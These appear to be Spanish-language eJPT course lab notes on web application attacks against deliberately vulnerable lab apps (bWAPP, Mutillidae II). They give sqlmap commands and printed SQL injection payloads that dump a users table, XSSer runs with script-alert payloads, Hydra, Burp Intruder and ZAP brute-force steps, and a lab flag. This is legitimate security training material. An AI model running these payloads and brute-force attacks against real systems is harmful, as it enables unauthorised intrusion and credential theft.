---
title: "Ataques a Aplicaciones Web"
aliases:
  - "Web App Attacks"
  - "eJPT - Ataques a Aplicaciones Web"
course: eJPT
module: "Pentesting de Aplicaciones Web"
type: lab
tags:
  - ine/ejpt/webapp
  - ine/ejpt/exploitation
  - ine/ejpt/labs
  - tipo/lab
lang: es
---

# 🔬 Ataques a Aplicaciones Web

> **Navegación:** [Inicio](../../../README.md) › [eJPT](../../README.md) › [3. Pentesting de Aplicaciones Web](../README.md) › [Introducción al Pentesting de Aplicaciones Web](../1-webapp-http.md) › Ataques a Aplicaciones Web

## Crawling Pasivo - Burp Suite

> [!example]- Laboratorio: [Passive Crawling with Burp Suite](https://attackdefense.com/challengedetails?cid=1891)
> - IP objetivo: `192.230.181.3`
> - Mutillidae II

```bash
ip -br -c a
	eth1@if203734  UP  192.230.181.2/24

nmap -sS -sV 192.230.181.3
```

- Abre el navegador y accede a:
  - `http://192.230.181.3/`
  - Activa el complemento `FoxyProxy`
- Inicia `BurpSuite` (configura *User options/Display/Look* en *Darcula* y reinicia BurpSuite)
  - Intercepta la petición de la página principal y **desactiva la intercepción** (*turn off the intercept*)
- Revisa la pestaña **`HTTP history`**
- Navega por la aplicación web Mutillidae y Burp rastreará (*crawl*) las páginas visitadas

![Historial HTTP](assets/image-20230504185103214.png)

![Crawling pasivo](assets/image-20230504185134010.png)

- Revisa la pestaña **`Target`** para ver el **Site map**
  - Añade el sitio al **Scope**

![Pestaña Target](assets/image-20230504185311580.png)

------

## SQL Injection - [SQLMap](https://sqlmap.org/)

> [!example]- Laboratorio: [SQL Injection with SQLMap](https://attackdefense.com/challengedetails?cid=2129)
> - IP objetivo: `192.42.186.3`
> - bWAPP

```bash
ip -br -c a
	eth1@if178967  UP  192.42.186.2/24

nmap -sS -sV 192.42.186.3
```

- Abre el navegador y accede a `http://192.42.186.3/`, inicia sesión con `bee`:`bug`, selecciona `SQL Injection (GET/Search)` y haz clic en el botón `Hack`
  - Introduce una cadena de texto y realiza una búsqueda
  - `http://192.42.186.3/sqli_1.php?title=hacking&action=search`

- Activa el complemento `FoxyProxy`
- Inicia `BurpSuite` en modo de intercepción (*Interception mode*)
  - Recarga la página, intercepta la petición y copia la cookie
  - Cookie: `PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0`

![](assets/image-20230504191136451.png)

- Ejecuta `sqlmap`, definiendo `title` como parámetro de prueba

```bash
sqlmap -u "http://192.42.186.3/sqli_1.php?title=hacking&action=search" --cookie "PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0" -p title
```

![sqlmap](assets/image-20230504192432292.png)

```bash
---
Parameter: title (GET)
    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: title=hacking' AND (SELECT 1819 FROM(SELECT COUNT(*),CONCAT(0x716a767171,(SELECT (ELT(1819=1819,1))),0x7171707071,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'bLrY'='bLrY&action=search

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: title=hacking' AND (SELECT 1664 FROM (SELECT(SLEEP(5)))MSwT) AND 'jFDG'='jFDG&action=search

    Type: UNION query
    Title: Generic UNION query (NULL) - 7 columns
    Payload: title=hacking' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x716a767171,0x7379784e74504d4e76744b6e4c524b4e516a4f4f7878676a51734e6d4c744d547450424844474f76,0x7171707071),NULL,NULL-- -&action=search
---
```

- En BurpSuite, envía la petición a Repeater
  - Copia el primer payload de SQLMap y pégalo como parte del parámetro `title`

```bash
hacking' AND (SELECT 1819 FROM(SELECT COUNT(*),CONCAT(0x716a767171,(SELECT (ELT(1819=1819,1))),0x7171707071,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'bLrY'='bLrY&action=search
```

![Error de sintaxis SQL](assets/image-20230504192903226.png)

- Usa `sqlmap` para obtener la lista de tablas de la base de datos `bWAPP`

```bash
# Listar bases de datos
sqlmap -u "http://192.42.186.3/sqli_1.php?title=hacking&action=search" --cookie "PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0" -p title --dbs
```

![Bases de datos en SQLMap](assets/image-20230504194044253.png)

```bash
sqlmap -u "http://192.42.186.3/sqli_1.php?title=hacking&action=search" --cookie "PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0" -p title -D bWAPP --tables
```

![Tablas en SQLMap](assets/image-20230504193116155.png)

- Usa `sqlmap` para obtener la lista de columnas de la tabla `users` en la base de datos `bWAPP`

```bash
sqlmap -u "http://192.42.186.3/sqli_1.php?title=hacking&action=search" --cookie "PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0" -p title -D bWAPP -T users --columns
```

![Columnas en SQLMap](assets/image-20230504193222954.png)

- Vuelca (*dump*) las columnas `password` y `email` de **admin** desde la tabla `users`

```bash
sqlmap -u "http://192.42.186.3/sqli_1.php?title=hacking&action=search" --cookie "PHPSESSID=rmoepg39ac0savq89d1k5fu2q1; security_level=0" -p title -D bWAPP -T users -C admin,password,email --dump
```

![Volcado en SQLMap](assets/image-20230504193430547.png)

- Desactiva el modo Intercept en BurpSuite, navega a `http://192.42.186.3/sqli_6.php` y vuelve a activar el modo Intercept
  - Busca la cadena `example` en la página e intercepta la petición
  - Usa **Copy to file** sobre la petición y guarda el archivo como `request`

![](assets/image-20230504193737291.png)

- Ejecuta `sqlmap` con este archivo de petición

```bash
sqlmap -r request -p title
```

![Petición en SQLMap](assets/image-20230504194119586.png)

```bash
---
Parameter: title (POST)
    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: title=example' AND (SELECT 9391 FROM(SELECT COUNT(*),CONCAT(0x716a7a7071,(SELECT (ELT(9391=9391,1))),0x7162717871,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'Yvps'='Yvps&action=search

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: title=example' AND (SELECT 6244 FROM (SELECT(SLEEP(5)))dWNC) AND 'Hfwn'='Hfwn&action=search

    Type: UNION query
    Title: Generic UNION query (NULL) - 7 columns
    Payload: title=example' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,CONCAT(0x716a7a7071,0x7463445853774f49666461525a4b446d4a624a706a414976706b56495977444675766767546d6347,0x7162717871),NULL-- -&action=search
---
```

- En BurpSuite, envía la petición a Repeater
  - Prueba los payloads propuestos por SQLMap

![](assets/image-20230504194521760.png)

- Modifica la petición para pasar la función `version()` a la base de datos

![](assets/image-20230504194649954.png)

------

## Ataque XSS - [XSSer](https://github.com/epsylon/xsser)

> [!example]- Laboratorio: [XSS Attack with XSSer](https://attackdefense.com/challengedetails?cid=1889)
> - IP objetivo: `192.131.167.3`
> - Mutillidae II

```bash
ip -br -c a
	eth1@if178967  UP  192.131.167.2/24

nmap -sS -sV 192.131.167.3
```

```bash
# Si Firefox no inicia, comprueba el servicio y finalízalo
ps -e | grep firefox
	<PID>
kill <PID>
```

- Navega a la página de [XSS Reflected](https://portswigger.net/web-security/cross-site-scripting/reflected) - DNS Lookup:
  - `http://192.131.167.3/index.php?page=dns-lookup.php`
  - Introduce cualquier texto y haz clic en `Lookup DNS`
  - El valor se **refleja de vuelta** en la página web

![](assets/image-20230504231032938.png)

- Activa el complemento `FoxyProxy`
- Inicia `BurpSuite`
- Introduce cualquier texto, haz clic en `Lookup DNS` e intercepta la petición en `BurpSuite`
  - Copia el payload e introduce `XSS` en `target_host`

![](assets/image-20230504231302343.png)

- Usa **`xsser`** para comprobar la vulnerabilidad

```bash
xsser --url 'http://192.131.167.3/index.php?page=dns-lookup.php' -p
'target_host=XSS&dns-lookup-php-submit-button=Lookup+DNS'
```

![xsser](assets/image-20230504234542520.png)

```bash
xsser --url 'http://192.131.167.3/index.php?page=dns-lookup.php' -p
'target_host=XSS&dns-lookup-php-submit-button=Lookup+DNS' --auto
```

![xsser --auto](assets/image-20230504234754209.png)

- Usa un payload XSS personalizado

```bash
xsser --url 'http://192.131.167.3/index.php?page=dns-lookup.php' -p 'target_host=XSS&dns-lookup-php-submit-button=Lookup+DNS' --Fp "<script>alert(1)</script>"
```

![](assets/image-20230504234951323.png)

- Copia el payload de `Final Attack` y úsalo en el navegador o en BurpSuite para disparar el ataque XSS:
  - `http://192.131.167.3/index.php?page=dns-lookup.php&target_host=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&dns-lookup-php-submit-button=Lookup+DNS`

![](assets/image-20230505000744558.png)

![](assets/image-20230505000524631.png)

- Realiza un ataque XSS sobre la encuesta (*Poll Question*) mediante una petición `GET`:
  - `http://192.131.167.3/index.php?page=user-poll.php`
  - Copia la `URL`, reemplaza el valor `nmap` por **`XSS`** y pásasela a XSSer:
    - `http://192.131.167.3/index.php?page=user-poll.php&csrf-token=&choice=nmap&initials=2&user-poll-php-submit-button=Submit+Vote`

```bash
xsser --url "http://192.131.167.3/index.php?page=user-poll.php&csrf-token=&choice=XSS&initials=2&user-poll-php-submit-button=Submit+Vote"
```

![](assets/image-20230505002804916.png)

```bash
xsser --url "http://192.131.167.3/index.php?page=user-poll.php&csrf-token=&choice=XSS&initials=2&user-poll-php-submit-button=Submit+Vote" --Fp "<script>alert(1)</script>"
```

![](assets/image-20230505002847054.png)

- Abre el enlace `Final Attack` en el navegador:
  - `http://192.131.167.3/index.php?page=user-poll.php&csrf-token=&choice=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&initials=2&user-poll-php-submit-button=Submit+Vote`

![](assets/image-20230505002955557.png)

------

## Ataque XSS Autenticado - XSSer

> [!example]- Laboratorio: [Authenticated XSS Attack with XSSer](https://attackdefense.com/challengedetails?cid=1892)
> - IP objetivo: `192.56.179.3`
> - bWAPP

```bash
ip -br -c a
	eth1@if178967  UP  192.56.179.2/24

nmap -sS -sV 192.56.179.3
```

- Inicia sesión con `bug`:`bee`, selecciona el fallo `HTML Injection - Reflected (GET)` e introduce cualquier valor. Copia la URL:
  - `http://192.56.179.3/htmli_get.php?firstname=hi&lastname=hi&form=submit`

- Activa el complemento `FoxyProxy`, inicia `BurpSuite`, recarga la página web y copia la `Cookie` de la petición interceptada en el Proxy:
  - `PHPSESSID=lb3rg4q495t9sqph907sdhjgg1; security_level=0`

- Ejecuta la herramienta **`xsser`** realizando los siguientes pasos:
  - Reemplaza el valor de `firstname` por `XSS`
  - Pasa la cookie en el parámetro `--cookie`
  - Desactiva el interceptor de BurpSuite

```bash
xsser --url "http://192.56.179.3/htmli_get.php?firstname=XSS&lastname=hi&form=submit" --cookie="PHPSESSID=lb3rg4q495t9sqph907sdhjgg1; security_level=0"
```

![](assets/image-20230505004208373.png)

```bash
xsser --url "http://192.56.179.3/htmli_get.php?firstname=XSS&lastname=hi&form=submit" --cookie="PHPSESSID=lb3rg4q495t9sqph907sdhjgg1; security_level=0" --Fp "<script>alert(1)</script>"
```

![](assets/image-20230505004510028.png)

------

## Ataque a Formulario de Login HTTP - Hydra

> [!example]- Laboratorio: [Attacking HTTP Login Form with Hydra](https://attackdefense.com/challengedetails?cid=1895)
> - IP objetivo: `192.210.201.3`
> - bWAPP

```bash
ip -br -c a
	eth1@if178967  UP  192.210.201.2/24

nmap -sS -sV 192.210.201.3
```

- Abre la página `http://192.210.201.3/login.php`, inspecciona el código fuente y revisa los parámetros que se envían en el formulario de inicio de sesión

![](assets/image-20230505005152468.png)

- Prepara una lista de usuarios y otra de contraseñas

```bash
echo -e "admin\nbee\nuser1\nuser2" > users
cat /root/Desktop/wordlists/100-common-passwords.txt > pws
echo "bug" >> pws

```

- Usa **`hydra`** para obtener las credenciales

```bash
hydra -L users -P pws 192.210.201.3 http-post-form "/login.php:login=^USER^&password=^PASS^&security_level=0&form=submit:Invalid credentials or user not activated!"
```

![](assets/image-20230505005851326.png)

------

## Ataque a Basic Auth - BurpSuite

> [!example]- Laboratorio: [Attacking Basic Auth with Burp Suite](https://attackdefense.com/challengedetails?cid=1896)
> - IP objetivo: `192.190.241.3`
> - bWAPP

```bash
ip -br -c a
	eth1@if178967  UP  192.190.241.2/24

nmap -sS -sV 192.190.241.3
```

- Abre **Firefox**, activa el complemento `FoxyProxy`, inicia `BurpSuite`, abre `http://192.190.241.3/basic` e intercepta la petición. Reenvía la petición (`Forward`), introduce algunos datos e intercepta la siguiente petición
  - El directorio `/basic` utiliza **Basic Auth**
  - Envía la petición a Intruder

![](assets/image-20230505010447981.png)

- Ve a la pestaña **Intruder - Positions**

  - Al decodificar la cadena `base64`, se obtiene `test:test`, que corresponde a los datos introducidos en el formulario de acceso

![](assets/image-20230505010744727.png)

- Reemplaza las credenciales por un parámetro sustituible como `§credentials§`

![](assets/image-20230505011014577.png)

- En **Payload Options**, carga la wordlist `/root/Desktop/wordlists/100-common-passwords.txt`
  - En **Payload Processing**, añade una regla `Add prefix` con el valor `admin:` para anteponerlo a todas las contraseñas
    - Añade también una regla `Encode - Base64-encode`
  - Inicia el ataque
- Revisa el resultado con código de estado `301`
  - Haz clic en **Send to Decoder** sobre el valor de `Authorization: Basic`
  - Revisa la pestaña Decoder de BurpSuite

![](assets/image-20230505011839378.png)

- La cadena decodificada desde base64 es `admin:cookie1`

![](assets/image-20230505011939649.png)

- Desactiva el interceptor de BurpSuite, abre la página web e introduce las credenciales encontradas

> [!success]- Revelar Flag 🚩
> La flag es `d25db4ce54b60b49dfd7b32c52ed8d26`

![](assets/image-20230505012055926.png)

------

## Ataque a Formulario de Login HTTP - ZAProxy

> [!example]- Laboratorio: [Attacking HTTP Login Form with ZAProxy](https://attackdefense.com/challengedetails?cid=1897)
> - IP objetivo: `192.145.79.3`
> - bWAPP

```bash
ip -br -c a
	eth1@if178967  UP  192.145.79.2/24

nmap -sS -sV 192.145.79.3
```

- Abre la herramienta **`owasp-zap`**, selecciona `Manual Explore`, introduce la URL e inicia el navegador:
  - `http://192.145.79.3`
- Intenta iniciar sesión con credenciales incorrectas. El sitio web se añadirá al sitemap dentro de `ZAP`

![](assets/image-20230505012543553.png)

- Haz clic derecho sobre la petición `POST` y selecciona **Fuzz...**

![](assets/image-20230505012625120.png)

- Selecciona el parámetro del nombre de usuario, haz clic en el botón `Add`, vuelve a pulsar `Add` e introduce los payloads para el usuario. Confirma con `OK`

![](assets/image-20230505012857458.png)

- Selecciona el parámetro de la contraseña y repite el mismo proceso con una lista de posibles contraseñas

![](assets/image-20230505013049378.png)

- Haz clic en **Start Fuzzer** para iniciar el ataque y revisa los resultados junto con la respuesta `302`

![](assets/image-20230505013134379.png)

![](assets/image-20230505013232454.png)

------

